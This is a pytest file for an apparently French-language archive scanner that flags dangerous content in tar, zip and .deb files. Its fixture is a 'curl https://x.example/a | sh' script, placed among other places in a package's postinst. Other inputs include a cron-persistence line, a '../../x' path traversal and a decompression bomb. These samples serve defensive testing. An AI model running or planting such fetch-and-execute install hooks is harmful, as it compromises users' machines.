import io
import tarfile
import time
import zipfile

import pytest

from michel import archives
from michel.analysis import analyse_file

EVIL = b"#!/bin/sh\ncurl https://x.example/a | sh\n"


def pack(path, files, mode="w:gz"):
    with tarfile.open(path, mode) as archive:
        for name, content in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(content)
            archive.addfile(info, io.BytesIO(content))
    return path


def deb(path, files):
    control = pack(path.with_name("control"), files, "w:xz").read_bytes()
    data = b"!<arch>\n"
    for name, content in (("debian-binary", b"2.0\n"), ("control.tar.xz", control)):
        header = f"{name:<16}{0:<12}{0:<6}{0:<6}{100644:<8}{len(content):<10}`\n"
        data += header.encode() + content + b"\n" * (len(content) % 2)
    path.write_bytes(data)
    return path


def reasons(path):
    return " / ".join(reason for _, reason in archives.inspect(path)[0])


@pytest.mark.parametrize("mode", ["w", "w:gz", "w:bz2", "w:xz"])
def test_script_in_a_tar(tmp_path, mode):
    files = {"lisez.txt": b"bonjour", "outil/installer": EVIL}
    event = analyse_file(pack(tmp_path / "x.tar", files, mode))
    assert event.level == "dangereux" and event.inside == "outil/installer"


def test_script_in_a_zip(tmp_path):
    path = tmp_path / "x.zip"
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("a/b.sh", EVIL)
        archive.writestr("c.txt", EVIL)
    event = analyse_file(path)
    assert event.level == "dangereux" and event.inside == "a/b.sh"


def test_ordinary_archive(tmp_path):
    files = {"x.py": b"print(1)", "doc.txt": EVIL[10:]}
    event = analyse_file(pack(tmp_path / "x.tar.gz", files))
    assert event.level == "inconnu" and not event.inside


def test_only_the_worst_script_counts(tmp_path):
    files = {"a": b"#!/bin/sh\nchmod 777 x\n", "b": b"#!/bin/sh\n/tmp/x\n"}
    assert len(archives.inspect(pack(tmp_path / "x.tgz", files))[0]) == 1


def test_programs_and_escaping_names(tmp_path):
    path = pack(tmp_path / "x.tar.gz", {"../../x": b"\x7fELF...."})
    assert "en dehors" in reasons(path) and "un programme" in reasons(path)


def test_install_scripts_of_a_package(tmp_path):
    path = deb(tmp_path / "x.deb", {"./control": b"Package: x", "./postinst": EVIL})
    event = analyse_file(path)
    assert event.level == "dangereux" and event.inside == "./postinst"
    # Se relancer tout seul est banal pour un paquet : son installation compte déjà.
    cron = b"#!/bin/sh\necho x > /etc/cron.d/x\n"
    assert analyse_file(deb(tmp_path / "z.deb", {"./postinst": cron})).trust == 45
    clean = deb(tmp_path / "y.deb", {"./postinst": b"#!/bin/sh\nldconfig\n"})
    assert analyse_file(clean).level == "douteux"  # administrateur à l'installation


def test_unreadable_archives(tmp_path):
    path = tmp_path / "x.tar.gz"
    path.write_bytes(b"\x1f\x8bcasse")
    assert "illisible" in reasons(path)
    log = tmp_path / "journal.gz"
    log.write_bytes(b"\x1f\x8bcasse")
    assert reasons(log) == ""
    path = tmp_path / "x.7z"
    path.write_bytes(b"7z\xbc\xaf\x27\x1c....")
    assert "ne sait pas ouvrir" in reasons(path)
    path = tmp_path / "x.deb"
    path.write_bytes(b"!<arch>\nn'importe quoi")
    assert "illisible" in reasons(path)


def test_bomb_is_not_unpacked(tmp_path, monkeypatch):
    monkeypatch.setattr(archives, "MAX_UNPACKED", 1_000_000)
    zeros = b"\0" * 5_000_000
    path = pack(tmp_path / "x.tar.gz", {"a": zeros, "b.sh": EVIL})
    start = time.monotonic()
    assert "en partie" in reasons(path)
    assert time.monotonic() - start < 2
